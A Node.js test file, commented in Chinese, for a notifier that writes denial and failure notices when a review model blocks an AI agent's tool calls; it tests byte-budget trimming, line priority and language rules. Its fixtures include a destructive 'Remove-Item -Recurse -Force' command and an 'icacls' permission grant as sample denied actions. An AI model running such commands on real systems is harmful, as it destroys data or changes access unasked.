      `${language}/${max}: 理由与等级保留，固定行与命令整行让位`);
  }
  // 只放得下决定与英文原句：固定行、理由、等级都整行让位。
  for (const [language, max] of [['zh', 380], ['en', 380]]) {
    const text = await send(language, max);
    assert.ok(Buffer.byteLength(text, 'utf8') <= max, `${language}/${max}: 不超上限`);
    assert.deepEqual(text.split('\n'), [headOf(language), SAFETY_CONSTRAINT_EN, '…'], `${language}/${max}: 只留下决定与英文原句，其余整行让位`);
  }
  // 极小预算：拒绝句整行优先，英文原句最后才截成前缀；输出始终不超过用户设置的字节上限。
  for (const [language, budget] of [['zh', 140], ['en', 140], ['zh', 260], ['en', 260], ['en', 300]]) {
    const text = await send(language, budget);
    assert.ok(Buffer.byteLength(text, 'utf8') <= budget, `${language}/${budget}: 极小预算也不超过上限`);
    assert.ok(text.length > 0, `${language}/${budget}: 仍有可见内容`);
    assert.equal(text.split('\n')[0], headOf(language), `${language}/${budget}: 拒绝句整行保留`);
    assert.ok(!text.includes(SAFETY_CONSTRAINT_EN), `${language}/${budget}: 整句放不下时如实保留前缀`);
    assert.ok(text.split(SAFETY_CONSTRAINT_EN).length - 1 <= 1, `${language}/${budget}: 英文原句最多出现一次`);
    assert.ok(text.includes('…'), `${language}/${budget}: 截断可见`);
    assert.doesNotMatch(text, /审查模型的理由：|风险等级：|用户同意只改变授权范围|不得用变通办法|命令：|Command: /u, `${language}/${budget}: 被省略行整行让位`);
  }
});

test('裁剪按预算逐层保留决定、理由、等级、固定行与命令摘录，省略行整行让位', async () => {
  const longBinding = { toolName: 'pwsh', target: 'workspace-write', arguments: { command: `icacls D:\\Q\\proj /grant Users:R ${'x'.repeat(300)}` } };
  const send = async (spec, max) => {
    const sent = [];
    await createNotifier({
      settings: () => ({ inject: 'all', language: spec.language, injectMaxBytes: max, redactPatterns: [] }),
      deliver: (agent, text) => sent.push(text),
    }).notify({ ...spec, agent: { id: 'ag' } });
    return sent[0];
  };
  const riskSpec = (language = 'zh') => ({
    kind: 'model-deny', language, binding: longBinding,
    conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: language === 'zh' ? '删除了唯一的备份' : 'deletes the only backup', policyLoaded: true },
  });
  const headOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 0)
    .replace('{action}', language === 'zh' ? 'pwsh（请求 workspace-write）' : 'pwsh (requested workspace-write)')}`;
  const reasonOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 1)
    .replace('{reason}', language === 'zh' ? '删除了唯一的备份' : 'deletes the only backup')}`;
  const levelOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 2)
    .replace('{risk}', RISK_WORD[language].critical)}`;
  const conditionLine = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${conditionOf(language)}`;
  const constraintLine = () => `${HEAD_ZH}${constraintZhOf()}`;
  // 700：固定行只拿剩余预算，理由与等级先保留；命令整行让位。
  const at700 = await send(riskSpec('zh'), 700);
  const rows700 = at700.split('\n');
  assert.ok(Buffer.byteLength(at700, 'utf8') <= 700);
  assert.equal(rows700[0], headOf('zh'), '700：拒绝句整行保留');
  assert.equal(at700.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '700：英文原句整句只一次');
  assert.ok(rows700.includes(reasonOf('zh')), '700：理由整行保留');
  assert.ok(rows700.includes(levelOf('zh')), '700：等级整行保留');
  assert.ok(rows700.indexOf(reasonOf('zh')) < rows700.findIndex((row) => row.startsWith(`${HEAD_ZH}用户同意只改变授权范围`)), '700：理由排在适用条件之前');
  assert.ok(rows700.some((row) => row.startsWith(`${HEAD_ZH}用户同意只改变授权范围`)), '700：适用条件短前缀出现');
  assert.ok(rows700.some((row) => row.startsWith(`${HEAD_ZH}不得用变通办法`)), '700：中文安全说明短前缀出现');
  assert.doesNotMatch(at700, /命令：/u, '700：命令整行让位');
  assert.ok(!rows700.includes('…'), '700：前缀已带省略号，不再追加独立省略行');
  assert.ok(rows700.some((row) => row.endsWith('…')), '700：截断在前缀行末可见');
  // 900：固定行前缀更大，理由、等级仍在，命令仍整行让位。
  const at900 = await send(riskSpec('zh'), 900);
  const rows900 = at900.split('\n');
  assert.ok(Buffer.byteLength(at900, 'utf8') <= 900);
  assert.equal(rows900[0], headOf('zh'), '900：拒绝句整行保留');
  assert.equal(at900.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '900：英文原句整句只一次');
  assert.ok(rows900.includes(reasonOf('zh')), '900：理由整行未被固定行挤掉');
  assert.ok(rows900.includes(levelOf('zh')), '900：等级整行未被固定行挤掉');
  assert.ok(rows900.some((row) => row.startsWith(`${HEAD_ZH}用户同意只改变授权范围`)), '900：适用条件前缀出现');
  assert.ok(rows900.some((row) => row.startsWith(`${HEAD_ZH}不得用变通办法`)), '900：中文安全说明前缀出现');
  assert.doesNotMatch(at900, /命令：/u, '900：命令整行让位');
  assert.ok(!rows900.includes('…'), '900：不出现第二个省略行');
  assert.ok(rows900.some((row) => row.endsWith('…')), '900：截断在前缀行末可见');
  // 1000：固定行整行放得下；命令仍放不下，此时才补独立的省略标记行。
  const at1000 = await send(riskSpec('zh'), 1000);
  assert.ok(Buffer.byteLength(at1000, 'utf8') <= 1000);
  assert.deepEqual(at1000.split('\n'), [headOf('zh'), reasonOf('zh'), levelOf('zh'), conditionLine('zh'), constraintLine(), SAFETY_CONSTRAINT_EN, '…'],
    '1000：理由与等级保留，固定行整行出现，命令让位');
  // 500：固定行连最小前缀都放不下时整套让位，理由与等级仍保留。
  const at500 = await send(riskSpec('zh'), 500);
  assert.ok(Buffer.byteLength(at500, 'utf8') <= 500);
  assert.deepEqual(at500.split('\n'), [headOf('zh'), reasonOf('zh'), levelOf('zh'), SAFETY_CONSTRAINT_EN, '…'],
    '500：固定行让位给理由与等级');
  // 420：余量够放等级与英文原句，但不够理由；固定行让位，等级不被更低优先级内容挤掉。
  const at420 = await send(riskSpec('zh'), 420);
  assert.ok(Buffer.byteLength(at420, 'utf8') <= 420);
  assert.deepEqual(at420.split('\n'), [headOf('zh'), levelOf('zh'), SAFETY_CONSTRAINT_EN, '…'],
    '420：只留下决定、等级与英文原句，其余整行让位');
  // 320：预算连整句英文原句都放不下；拒绝句整行优先，英文原句最后才截，输出仍不超上限。
  const at320 = await send(riskSpec('zh'), 320);
  const rows320 = at320.split('\n');
  assert.ok(Buffer.byteLength(at320, 'utf8') <= 320, '320：输出不超过上限');
  assert.equal(rows320[0], headOf('zh'), '320：拒绝句整行保留');
  assert.ok(!at320.includes(SAFETY_CONSTRAINT_EN), '320：整句放不下时如实保留前缀');
  assert.ok(at320.includes('…'), '320：截断可见');
  assert.equal(rows320.length, 2, '320：只留拒绝句与英文前缀，不留下其他残句');
  assert.doesNotMatch(at320, /审查模型的理由：|风险等级：|用户同意只改变授权范围|不得用变通办法|命令：/u, '320：被省略行整行让位');
  // 260 other 分类：保留决定、理由与等级；旧 missingScope 不再选授权句，命令整行放不下时让位。
  const auth = await send({
    kind: 'model-deny', language: 'zh', binding: longBinding,
    conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: 'D:\\Q\\proj', rationale: '授权不足' },
  }, 260);
  assert.ok(Buffer.byteLength(auth, 'utf8') <= 260);
  assert.equal(auth.split('\n')[0], headOf('zh'), '260：拒绝句整行保留');
  assert.doesNotMatch(auth, /现有授权没有覆盖/u, '260：旧 missingScope 不选句');
  assert.match(auth, /审查模型的理由：授权不足/u, '理由整行保留');
  assert.match(auth, /风险等级：高/u, '等级整行保留');
  assert.doesNotMatch(auth, /命令：/u, '260：命令整行让位');
  // 未分类拒绝把理由放在原稿理由行：截断后要补「只包含部分理由」，不能静默截断。
  const unclassified = await send({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'low', rationale: '理由'.repeat(100) } }, 140);
  assert.ok(Buffer.byteLength(unclassified, 'utf8') <= 140);
  assert.equal(unclassified.split('\n')[0], headOf('zh'), '140：拒绝句整行保留');
  assert.doesNotMatch(unclassified, /审查模型的理由：|本通知只包含部分理由。/u, '140 字节放不下理由前缀时整行让位');
  assert.match(unclassified, /风险等级：低/u, '140 字节：等级仍保留');
  assert.equal(unclassified.split('\n').at(-1), '…', '140 字节：独立省略标记可见');
  const unclassifiedLonger = await send({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'low', rationale: '理由'.repeat(100) } }, 240);
  assert.ok(Buffer.byteLength(unclassifiedLonger, 'utf8') <= 240);
  assert.match(unclassifiedLonger, /审查模型的理由：/u);
  assert.match(unclassifiedLonger, /本通知只包含部分理由。/u);
  assert.match(unclassifiedLonger, /风险等级：低/u, '240 字节：等级未被部分理由挤掉');
  assert.ok(!unclassifiedLonger.split('\n').includes('…'), '240 字节：理由行已带省略号，不再追加独立省略行');
  const unclassifiedEn = await send({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { risk: 'low', rationale: 'reason '.repeat(60) } }, 230);
  assert.ok(Buffer.byteLength(unclassifiedEn, 'utf8') <= 230);
  assert.match(unclassifiedEn, /Reviewer’s reason:/u);
  assert.match(unclassifiedEn, /this notice includes only part of the rationale/u);
  assert.match(unclassifiedEn, /Risk level: Low/u, 'en/230：等级未被部分理由挤掉');
  assert.ok(!unclassifiedEn.split('\n').includes('…'), 'en/230：理由行已带省略号，不再追加独立省略行');
  // 理由里引用英文安全原句：整行放得下时保留该理由行（句在行内一次）；放不下时整行让位并另附独立整句。
  const quotedWide = await send({ kind: 'model-deny', language: 'zh', binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'high', rationale: `模型理由引用英文安全句：${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } }, 600);
  assert.ok(Buffer.byteLength(quotedWide, 'utf8') <= 600);
  assert.equal(quotedWide.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '600：英文安全原句只完整出现一次');
  assert.match(quotedWide, /审查模型的理由：模型理由引用英文安全句：/u, '600：理由行整行保留');
  assert.match(quotedWide, /审查模型拒绝了 pwsh/u, '600：拒绝句不被理由行挤掉');
  assert.match(quotedWide, /用户同意只改变授权范围/u, '600：固定行只占剩余预算出现前缀');
  assert.ok(!quotedWide.split('\n').includes('…'), '600：固定行已是前缀，不追加第二个省略行');
  const quoted = await send({ kind: 'model-deny', language: 'zh', binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'high', rationale: `模型理由引用英文安全句：${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } }, 900);
  assert.ok(Buffer.byteLength(quoted, 'utf8') <= 900);
  assert.equal(quoted.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '900：英文安全原句只完整出现一次');
  assert.match(quoted, /审查模型拒绝了 pwsh/u, '900：拒绝句不被理由行挤掉');
  assert.match(quoted, /用户同意只改变授权范围/u, '900：固定行前缀出现');
  assert.doesNotMatch(quoted, /命令：/u, '900：命令仍整行让位');
  // 400：含原句的理由行放不下；该行整行让位，改由独立整行保留英文原句（整句只出现一次）。
  const quotedTight = await send({ kind: 'model-deny', language: 'zh', binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'high', rationale: `模型理由引用英文安全句：${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } }, 400);
  assert.ok(Buffer.byteLength(quotedTight, 'utf8') <= 400);
  assert.equal(quotedTight.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '400：英文安全原句整句只出现一次');
  assert.doesNotMatch(quotedTight, /模型理由引用英文安全句：/u, '400：含原句的理由行整行让位，不留残句');
  assert.match(quotedTight, /审查模型拒绝了 pwsh/u, '400：拒绝句仍在');
  assert.match(quotedTight, /风险等级：高/u, '400：等级留在英文原句之前');
  // 英文通知同理：理由行放得下时句在行内一次；放不下时该行整行让位并另附独立整句。
  const quotedWideEn = await send({ kind: 'model-deny', language: 'en', binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'high', rationale: `Reviewer note: ${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } }, 600);
  assert.ok(Buffer.byteLength(quotedWideEn, 'utf8') <= 600);
  assert.equal(quotedWideEn.split(SAFETY_CONSTRAINT_EN).length - 1, 1, 'en/600：英文安全原句只完整出现一次');
  assert.match(quotedWideEn, /Reviewer’s reason: Reviewer note: /u, 'en/600：理由行整行保留');
  assert.match(quotedWideEn, /User consent changes only/u, 'en/600：固定行只占剩余预算出现前缀');
  assert.ok(!quotedWideEn.split('\n').includes('…'), 'en/600：固定行已是前缀，不追加第二个省略行');
  const quotedTightEn = await send({ kind: 'model-deny', language: 'en', binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'high', rationale: `Reviewer note: ${SAFETY_CONSTRAINT_EN}`, policyLoaded: true } }, 400);
  assert.ok(Buffer.byteLength(quotedTightEn, 'utf8') <= 400);
  assert.equal(quotedTightEn.split(SAFETY_CONSTRAINT_EN).length - 1, 1, 'en/400：英文安全原句整句只出现一次');
  assert.doesNotMatch(quotedTightEn, /Reviewer note: /u, 'en/400：含原句的理由行整行让位，不留残句');
  assert.match(quotedTightEn, /The review model denied pwsh/u, 'en/400：拒绝句仍在');
  // 没有理由但有结构化禁止范围：仍先写「模型未提供判断理由」，再接禁止句，不能以禁止句代替缺理由句。
  for (const [language, missing] of [
    ['zh', '模型未提供判断理由。'],
    ['en', 'The model did not report a rationale.'],
  ]) {
    const text = await send({
      kind: 'model-deny', language, binding: BINDING, conclusion: { denialKind: 'prohibited' },
    }, 650);
    assert.ok(Buffer.byteLength(text, 'utf8') <= 650, `${language}/no-reason: 不超上限`);
    assert.ok(text.includes(missing), `${language}/no-reason: 缺理由句保留`);
    const prohibitLine = copyLine('6.4.6', '不能通过补授权解除的危险', language, 0);
    assert.ok(text.includes(prohibitLine), `${language}/no-reason: 禁止请示句保留`);
    assert.ok(text.indexOf(missing) < text.indexOf(prohibitLine), `${language}/no-reason: 缺理由句排在禁止请示句之前`);
    assert.doesNotMatch(text, /用户已禁止或撤销|The user prohibited or withdrew/u, `${language}/no-reason: 不从旧字段生成禁止范围句`);
  }
  // 整行会吃满预算的窄带：不预留标记时四行在 462 字节正好用尽，读者看不到还有行被省略；现在必须留出标记。
  const tightWhole = await send({
    kind: 'model-deny', language: 'zh', binding: longBinding,
    conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '删除了唯一的备份', policyLoaded: true },
  }, 462);
  const tightRows = tightWhole.split('\n');
  assert.ok(Buffer.byteLength(tightWhole, 'utf8') <= 462);
  assert.deepEqual(tightRows, [headOf('zh'), reasonOf('zh'), SAFETY_CONSTRAINT_EN, '…'],
    '462：整行不再吃满预算，省略标记有位置');
  // 内容预算恰好被理由、等级、拒绝句与英文原句用尽：标记由预留字节承担。
  const exactWhole = await send({
    kind: 'model-deny', language: 'zh', binding: longBinding,
    conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '删除了唯一的备份', policyLoaded: true },
  }, 466);
  assert.ok(Buffer.byteLength(exactWhole, 'utf8') <= 466);
  assert.deepEqual(exactWhole.split('\n'), [headOf('zh'), reasonOf('zh'), levelOf('zh'), SAFETY_CONSTRAINT_EN, '…'],
    '466：整行恰好用尽内容预算，仍保留省略标记');
  // 整行文本本身以「…」结尾：它不是一个省略信号；别的行被省略时仍须补标记。
  const trailingEllipsis = await send({
    kind: 'model-deny', language: 'zh', binding: longBinding,
    conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '删除了唯一的备份…', policyLoaded: true },
  }, 500);
  const trailingRows = trailingEllipsis.split('\n');
  const trailingReason = `${HEAD_ZH}审查模型的理由：删除了唯一的备份…`;
  assert.ok(trailingRows.includes(trailingReason), '自然以「…」结尾的理由整行保留');
  assert.deepEqual(trailingRows, [headOf('zh'), trailingReason, levelOf('zh'), SAFETY_CONSTRAINT_EN, '…'],
    '自然以「…」结尾的整行被选中、另有行省略时仍补标记');
});

test('按 §4.3 次序，高优先级类别不因预算增加而消失', async () => {
  const longBinding = { toolName: 'pwsh', target: 'workspace-write', arguments: { command: `icacls D:\\Q\\proj /grant Users:R ${'x'.repeat(300)}` } };
  const send = async (language, max) => {
    const sent = [];
    await createNotifier({
      settings: () => ({ inject: 'all', language, injectMaxBytes: max, redactPatterns: [] }),
      deliver: (agent, text) => sent.push(text),
    }).notify({ kind: 'model-deny', language, agent: { id: 'ag' }, binding: longBinding, conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: language === 'zh' ? '删除了唯一的备份' : 'deletes the only backup', policyLoaded: true } });
    return sent[0];
  };
  const headOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 0)
    .replace('{action}', language === 'zh' ? 'pwsh（请求 workspace-write）' : 'pwsh (requested workspace-write)')}`;
  const categoriesOf = (text, language) => {
    const rows = text.split('\n');
    const head = language === 'zh' ? HEAD_ZH : HEAD_EN;
    return {
      head: rows[0] === headOf(language),
      enWhole: text.split(SAFETY_CONSTRAINT_EN).length - 1 === 1,
      reason: rows.some((row) => row.startsWith(`${head}审查模型的理由：`) || row.startsWith(`${head}Reviewer’s reason:`)),
      risk: rows.some((row) => row.startsWith(`${head}风险等级：`) || row.startsWith(`${head}Risk level:`)),
      conditions: rows.some((row) => row.startsWith(`${head}用户同意只改变授权范围`)
        || row.startsWith(`${head}不得用变通办法`)
        || row.startsWith(`${head}User consent changes`)),
      command: rows.some((row) => row.startsWith('命令：') || row.startsWith('Command: ')),
    };
  };
  const budgets = {
    zh: [300, 380, 400, 420, 460, 500, 600, 700, 900, 1000, 1100, 1300],
    en: [300, 380, 420, 480, 500, 660, 760, 1000],
  };
  const order = ['enWhole', 'reason', 'risk', 'conditions', 'command'];
  // 只检验选定档位之间：若某类别消失，必须同时有新出现、次序更高的类别来解释（例如理由出现可让等级让位）。
  // 不保证任意字节边界所有类别都只增不减，也不代替逐行原文与固定行共享余量的断言。
  for (const language of ['zh', 'en']) {
    let previous;
    for (const budget of budgets[language]) {
      const text = await send(language, budget);
      assert.ok(Buffer.byteLength(text, 'utf8') <= budget, `${language}/${budget}: 不超上限`);
      assert.ok(text.split(SAFETY_CONSTRAINT_EN).length - 1 <= 1, `${language}/${budget}: 英文原句最多一次`);
      const current = categoriesOf(text, language);
      if (previous !== undefined) {
        for (const key of order) {
          if (!previous[key] || current[key]) continue;
          const higherAppeared = order.slice(0, order.indexOf(key)).some((higher) => current[higher] && !previous[higher]);
          assert.ok(higherAppeared, `${language}/${budget}: ${key} 消失时没有出现更高优先级类别`);
        }
      }
      previous = current;
    }
  }
  // 420→460→500：460 增加更高优先级的理由，等级可以为理由让位；500 两者都在，固定行仍整行让位。
  const risk420 = await send('zh', 420);
  const risk460 = await send('zh', 460);
  const risk500 = await send('zh', 500);
  assert.match(risk420, /风险等级：严重/u, '420：等级保留');
  assert.match(risk460, /审查模型的理由：删除了唯一的备份/u, '460：更高优先级的理由出现');
  assert.doesNotMatch(risk460, /风险等级：严重/u, '460：等级为更高优先级的理由让位');
  assert.ok(risk460.endsWith('\n…'), '460：省略标记仍在');
  assert.match(risk500, /风险等级：严重/u, '500：等级不被后出现的理由或固定行挤掉');
  assert.match(risk500, /审查模型的理由：删除了唯一的备份/u, '500：理由保留');
  assert.doesNotMatch(risk420, /审查模型的理由：/u, '420：理由放不下时整行让位');
  assert.doesNotMatch(risk500, /用户同意只改变授权范围|不得用变通办法/u, '500：固定行未挤占理由与等级');
});

test('缺事实的未核实通知不写成授权不覆盖，不把判断推给用户', () => {
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: '该操作是否属于本次任务', scopeGuard: { status: 'unverified', reason: '材料不足' }, limit: null });
  assert.match(zh, /无法核实/u);
  assert.doesNotMatch(zh, /请用户确认这个范围/u, '缺证不等于授权不覆盖，不能叫助手去问用户');
  const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: 'whether this action belongs to the task', scopeGuard: { status: 'unverified', reason: 'insufficient material' }, limit: null });
  assert.doesNotMatch(en, /ask the user to confirm its scope/iu);
});

test('人工通道不可用按故障说明，不写成人工等待超时', () => {
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, stage: 'waiting-human', failureCategory: 'human-unavailable', humanUnavailable: true, scopeGuard: { status: 'unverified', reason: '用户没有点名这个对象' } });
  assert.match(zh, /人工审批不可用/u);
  assert.doesNotMatch(zh, /人工等待超时/u);
  const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, stage: 'waiting-human', failureCategory: 'human-unavailable', humanUnavailable: true, scopeGuard: { status: 'unverified', reason: 'not named' } });
  assert.match(en, /manual approval unavailable/iu);
  assert.doesNotMatch(en, /timed out|timeout/iu);
  const timedOut = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, stage: 'waiting-human', failureCategory: 'human-timeout', humanExpired: true, scopeGuard: { status: 'unverified', reason: '用户没有点名这个对象' } });
  assert.match(timedOut, /等待人工作答超时/u);
  assert.doesNotMatch(timedOut, /人工审批不可用/u);
});

test('中文档通知：各通知类别及其处置行都是中文，整行英文只出现在需求指定的安全原句', () => {
  const fact = { category: 'review-timeout', field: 'reviewer.timeoutMs', adjustable: 'plugin', value: 180000, unit: 'ms', source: 'user', usage: 90000, usageUnit: 'ms', missing: [] };
  const service = { category: 'review-failed', field: null, adjustable: 'service', value: 4096, unit: 'tokens', source: null, usage: 1000, usageUnit: 'tokens', missing: [] };
  const command = { toolName: 'pwsh', target: 'workspace-write', arguments: { command: 'Remove-Item -Recurse -Force C:\\probe' } };
  const cases = [
    { label: '允许', spec: { kind: 'allowed' } },
    { label: '模型拒绝（安全分类）', spec: { kind: 'model-deny', conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '会删除不可恢复的数据', policyLoaded: true } } },
    { label: '模型拒绝（other 授权）', spec: { kind: 'model-deny', conclusion: { denialKind: 'other', risk: 'high', authorization: 'low', missingScope: '生产配置的写入', rationale: '未覆盖生产配置的写入' } } },
    { label: '模型拒绝（旧事实字段）', spec: { kind: 'model-deny', conclusion: { denialKind: 'other', risk: 'medium', unverifiedFact: '该项操作是否属于本次任务', rationale: '无法确认' } } },
    { label: '模型拒绝（禁止分类）', spec: { kind: 'model-deny', conclusion: { denialKind: 'prohibited', risk: 'high', prohibitedScope: '删除发布目录', rationale: '用户已禁止删除发布目录' } } },
    { label: '模型拒绝（只有理由）', spec: { kind: 'model-deny', conclusion: { rationale: '用户已禁止删除发布目录' } } },
    { label: '模型拒绝（没有理由）', spec: { kind: 'model-deny', conclusion: { risk: 'low' } } },
    { label: '模型拒绝（理由无法分类）', spec: { kind: 'model-deny', cause: 'unclassified', conclusion: { risk: 'low', rationale: '模型意见' } } },
    { label: '模型拒绝（缺等级）', spec: { kind: 'model-deny', conclusion: { rationale: '有理由但无等级' } } },
    { label: '模型拒绝（缺资料）', spec: { kind: 'model-deny', conclusion: { risk: 'high', unverifiedFact: '该项操作是否属于本次任务' } } },
    { label: '模型拒绝（策略不可用）', spec: { kind: 'model-deny', conclusion: { risk: 'low', rationale: '仅在相关范围内', policyLoaded: false } } },
    { label: '模型拒绝（授权不足缺等级）', spec: { kind: 'model-deny', conclusion: { missingScope: '生产配置的写入', rationale: '未覆盖生产配置' } } },
    { label: '模型拒绝（只给理由且危险）', spec: { kind: 'model-deny', conclusion: { risk: 'critical', rationale: '会删除不可恢复的数据' } } },
    { label: '模型拒绝（只给范围）', spec: { kind: 'model-deny', conclusion: { prohibitedScope: '删除发布目录', rationale: '不允许删除发布目录' } } },
    { label: '模型拒绝（授权低实报）', spec: { kind: 'model-deny', conclusion: { risk: 'low', authorization: 'low', rationale: '授权等级低' } } },
    { label: '专项规则', spec: { kind: 'rule-deny', decision: { kind: 'hard', rule: 'H1', reason: 'H1 命中' }, stage: 'screened', binding: { ...command, hardDeny: { hit: true, rule: 'H1', commandField: 'command', wrapped: 0 } } } },
    { label: '超过获准档位', spec: { kind: 'rule-deny', decision: {}, binding: { toolName: 'pwsh', target: 'danger-full-access', ceiling: 'workspace-write', hardDeny: { hit: false } } } },
    { label: '无法辨认动作', spec: { kind: 'rule-deny', decision: {}, binding: { toolName: 'pwsh', target: undefined, hardDeny: { hit: false } }, unknownReason: '升权目标无法识别' } },
    { label: '审查超时（带故障处）', spec: { kind: 'timeout', failureCategory: 'review-timeout', stage: 'reviewing', limit: fact } },
    { label: '排队到点', spec: { kind: 'timeout', failureCategory: 'queue-timeout', stage: 'queued', limit: null } },
    { label: '人工到点', spec: { kind: 'failure', failureCategory: 'human-timeout', humanExpired: true, stage: 'waiting-human' } },
    { label: '人工通道不可用', spec: { kind: 'failure', failureCategory: 'human-unavailable', humanUnavailable: true, stage: 'waiting-human' } },
    { label: '复核缺证', spec: { kind: 'failure', failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: '该操作是否属于本次任务', continueFrom: '会话当前轮次', limit: null } },
    { label: '模型调用失败', spec: { kind: 'failure', failureCategory: 'review-failed', failureCode: 'model-call-failed', stage: 'reviewing', limit: null } },
    { label: '原因未知', spec: { kind: 'failure', failureCategory: 'unknown', stage: 'reviewing' } },
    { label: '限流等待', spec: { kind: 'failure', failureCategory: 'review-failed', failureCode: 'rate-limit-wait-exceeded', stage: 'reviewing', provider: 'acme', providerWaitMs: 1500, limit: null } },
    { label: '服务侧限制', spec: { kind: 'failure', failureCategory: 'review-failed', failureCode: 'window-cannot-fit', stage: 'reviewing', limit: service } },
    { label: '插件已停止', spec: { kind: 'stopped' } },
    { label: '等待人工', spec: { kind: 'human-pending' } },
  ];
  // 整行只由 ASCII 字母与常用标点组成、且不止两个词，才算一行英文；命令原文等数据带「命令：」前缀，不计。
  const englishLine = /^[A-Za-z][A-Za-z0-9 ,;:.'"()[\]/-]*$/u;
  for (const { label, spec } of cases) {
    const text = composeNotification({ language: 'zh', binding: command, ...spec });
    assert.match(text, /[\u3400-\u9fff]/u, `${label}：中文档使用中文`);
    const english = text.split('\n').filter((line) => englishLine.test(line) && line.split(/\s+/u).length >= 3);
    assert.deepEqual(english.filter((line) => line !== SAFETY_CONSTRAINT_EN), [], `${label}：中文档不得有整行英文`);
  }
  // 安全原句只在安全拒绝时附一次（需求 §4.3）；适用条件是中文通知里的中文原文，中文另有安全说明。
  const safe = composeNotification({ language: 'zh', binding: command, kind: 'model-deny', conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '会删除不可恢复的数据', policyLoaded: true } });
  assert.equal(safe.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '指定英文原句只附一次');
  assert.ok(safe.includes(SAFETY_CONDITION_ZH) && safe.includes(SAFETY_CONSTRAINT_ZH), '中文通知给适用条件与安全说明的中文原文');
  // 非安全拒绝即使加载了策略文件，也不附指定英文原句。
  const nonSafety = composeNotification({ language: 'zh', binding: command, kind: 'model-deny', conclusion: { risk: 'high', authorization: 'low', rationale: '授权不足', policyLoaded: true } });
  assert.ok(!nonSafety.includes(SAFETY_CONSTRAINT_EN), '授权不足不附指定英文原句');
});
